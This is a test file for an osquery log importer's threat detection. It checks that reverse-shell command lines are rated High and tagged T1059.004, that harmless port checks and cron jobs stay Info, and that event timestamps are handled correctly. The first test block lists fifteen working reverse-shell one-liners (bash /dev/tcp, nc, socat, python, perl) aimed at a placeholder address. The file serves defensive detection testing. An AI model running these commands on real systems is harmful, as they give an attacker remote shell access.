import { describe, it, expect } from "vitest";
import { parseOsqueryLog } from "../../src/analysis/osqueryImport.js";
import { CONFIRMED_EXFIL_MARKER, linkArchiveToExfil } from "../../src/analysis/exfilCorrelate.js";

const QUERY = 1760000000;
const QUERY_TIME = new Date(QUERY * 1000).toISOString();
const OWN = 1759000000;
const OWN_TIME = new Date(OWN * 1000).toISOString();

function parse(columns: object[], action = "added") {
  const lines = columns.map((c) =>
    JSON.stringify({ name: "q", hostIdentifier: "workstation-1", unixTime: QUERY, action, columns: c }),
  );
  return parseOsqueryLog(lines.join("\n"));
}
const one = (columns: object, action?: string) => parse([columns], action).events[0];
const asProcess = (cmdline: string) => one({ pid: "4410", path: "/bin/sh", cmdline, uid: "0" });
const asCrontab = (command: string) => one({ minute: "17", hour: "*", command, path: "/etc/crontab" });

const PEER = "192.0.2.10";

describe("osquery: a remote shell in a command row (#4262)", () => {
  it.each([
    `bash -i >& /dev/tcp/${PEER}/4444 0>&1`,
    `bash -c 'bash -i >& /dev/tcp/${PEER}/4444 0>&1'`,
    `sh -c bash -i >& /dev/tcp/${PEER}/4444 0>&1`,
    `/bin/bash -l -i > /dev/udp/${PEER}/4444 0<&1`,
    `0<&196;exec 196<>/dev/tcp/${PEER}/4444; sh <&196 >&196 2>&196`,
    `nc -e /bin/sh ${PEER} 4444`,
    `ncat ${PEER} 4444 --exec /bin/bash`,
    `ncat --sh-exec "/bin/bash -i" ${PEER} 4444`,
    `nc -c sh ${PEER} 4444`,
    `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:${PEER}:4444`,
    `socat TCP4:${PEER}:4444 EXEC:/bin/sh`,
    `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${PEER} 4444 >/tmp/f`,
    `mkfifo /tmp/f; /bin/bash -i < /tmp/f 2>&1 | openssl s_client -quiet -connect ${PEER}:4444 > /tmp/f`,
    `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("${PEER}",4444));os.dup2(s.fileno(),0);pty.spawn("sh")'`,
    `perl -e 'use Socket;$i="${PEER}";socket(S,PF_INET,SOCK_STREAM,6);exec("/bin/sh -i");'`,
  ])("is High with T1059.004: %s", (command) => {
    for (const e of [asProcess(command), asCrontab(command)]) {
      expect(e.severity).toBe("High");
      expect(e.mitreTechniques).toContain("T1059.004");
    }
  });

  it.each([
    // port health checks and wait loops
    "nc -z db 5432",
    "nc -z localhost 80 || exit 1",
    "nc -z db 5432 && echo -e ok",
    "until nc -z db 5432; do sleep 1; done",
    "echo ruok | nc localhost 2181 | grep -e imok",
    "timeout 1 bash -c '</dev/tcp/db/5432'",
    "timeout 1 bash -c </dev/tcp/db/5432",
    "bash -c 'cat < /dev/null > /dev/tcp/db/5432'",
    `bash -c 'exec 3<>/dev/tcp/localhost/8080; echo -e "GET /health HTTP/1.0\\r\\n\\r\\n" >&3; grep -q UP <&3'`,
    "exec 3<>/dev/tcp/localhost/8080 && cat <&3",
    // container health checks
    "pg_isready -U postgres",
    "redis-cli ping | grep PONG",
    // stock cron jobs
    "cd / && run-parts --report /etc/cron.hourly",
    "test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )",
    "command -v debian-sa1 > /dev/null && debian-sa1 1 1",
    "[ -x /usr/lib/php/sessionclean ] && /usr/lib/php/sessionclean",
    "cp -p /etc/shadow /var/backups/shadow.bak",
    // ordinary shells and relays
    "bash -i",
    "docker exec -it web sh -i",
    "socat TCP-LISTEN:8080,fork TCP:backend:80",
    'ssh -o ProxyCommand="nc -X 5 -x proxy:1080 %h %p" web',
  ])("stays Info: %s", (command) => {
    for (const e of [asProcess(command), asCrontab(command)]) {
      expect(e.severity).toBe("Info");
      expect(e.mitreTechniques).not.toContain("T1059.004");
    }
  });

  // `curl -f` fails on an HTTP error; it is not the `-F` of a form upload (#4282).
  it("leaves a curl health check Info", () => {
    for (const e of [
      asProcess("curl -f http://localhost/health || exit 1"),
      asCrontab("curl -f http://localhost/health || exit 1"),
    ]) {
      expect(e.severity).toBe("Info");
      expect(e.mitreTechniques).not.toContain("T1041");
    }
  });

  it("leaves an archive job followed by the health check without an exfiltration claim", () => {
    const events = parse([
      { pid: "4410", path: "/bin/sh", cmdline: "tar czf /tmp/logs.tgz /var/log/app", uid: "0" },
      { pid: "4411", path: "/bin/sh", cmdline: "curl -f http://localhost/health || exit 1", uid: "0" },
    ]).events.map((e, i) => ({
      ...e,
      id: `e${i}`,
      asset: "workstation-1",
      relatedFindingIds: [],
      sourceScreenshots: [],
      sources: ["osquery"],
    }));
    expect(events[0].mitreTechniques).toContain("T1560.001");
    expect(linkArchiveToExfil(events).some((e) => e.description.includes(CONFIRMED_EXFIL_MARKER))).toBe(
      false,
    );
  });

  it("is High in a shell history row too", () => {
    const e = one({ command: `ncat ${PEER} 4444 --exec /bin/bash`, time: "0" });
    expect(e.severity).toBe("High");
    expect(e.mitreTechniques).toContain("T1059.004");
  });

  it("leaves a /dev/tcp port check Info in a history row", () => {
    const check = "timeout 1 bash -c '</dev/tcp/db/5432'";
    expect(one({ command: check, time: "0" }).severity).toBe("Info");
  });

  it("reads a very long command line quickly", () => {
    const started = Date.now();
    for (const token of ["bash -i ", "nc -e ", "socat tcp: ", "mkfifo sh -i ", "python -c socket "])
      asProcess(token.repeat(100_000 / token.length));
    expect(Date.now() - started).toBeLessThan(5_000);
  });
});

describe("osquery: event and sign-in rows stand at their own time (#4262)", () => {
  const time = String(OWN);
  const event = { pid: "4410", path: "/usr/bin/id", cmdline: "id", time };
  const signIn = { username: "alice", tty: "pts/0", pid: "900", type: "7", time, host: PEER };

  it.each([
    ["process_events", { ...event, auid: "1000" }],
    ["an event row with uptime only", { ...event, uptime: "55" }],
    ["a blank auid column", { ...event, auid: "" }],
    ["user_events", { uid: "0", auid: "1000", message: "x", time }],
    ["last", signIn],
    ["a logout entry with no name", { ...signIn, username: "", type: "8" }],
    ["logged_in_users", { user: "alice", tty: "pts/0", host: PEER, time, type: "user" }],
  ])("takes its own time: %s", (_, columns) => {
    expect(one(columns).timestamp).toBe(OWN_TIME);
  });

  it.each([
    ["no time kept", "0", "added"],
    ["a time after the query", String(QUERY + 60), "added"],
    ["a removed row", time, "removed"],
    ["not an epoch", "12:30", "added"],
  ])("keeps the query time: %s", (_, value, action) => {
    for (const columns of [{ ...event, auid: "1000" }, signIn])
      expect(one({ ...columns, time: value }, action).timestamp).toBe(QUERY_TIME);
  });

  it.each([
    ["a log table", { time, datetime: "Oct  9 10:00:00", message: "x" }],
    ["a sign-in joined with its process", { ...signIn, cmdline: "-bash" }],
    ["a joined row with a blank command line", { ...signIn, cmdline: "" }],
    ["a subset of the event columns", { pid: "4410", path: "/usr/bin/id", cmdline: "id", time }],
  ])("keeps the query time: %s", (_, columns) => {
    expect(one(columns).timestamp).toBe(QUERY_TIME);
  });

  it("keeps two sign-ins from two addresses apart, each naming its terminal and address", () => {
    const later = { ...signIn, host: "192.0.2.20", time: String(OWN + 5_000_000 / 10) };
    const { events } = parse([signIn, later]);
    expect(events).toHaveLength(2);
    expect(events[0].description).toContain(`tty=pts/0, host=${PEER}`);
    expect(events[1].description).toContain("host=192.0.2.20");
  });
});
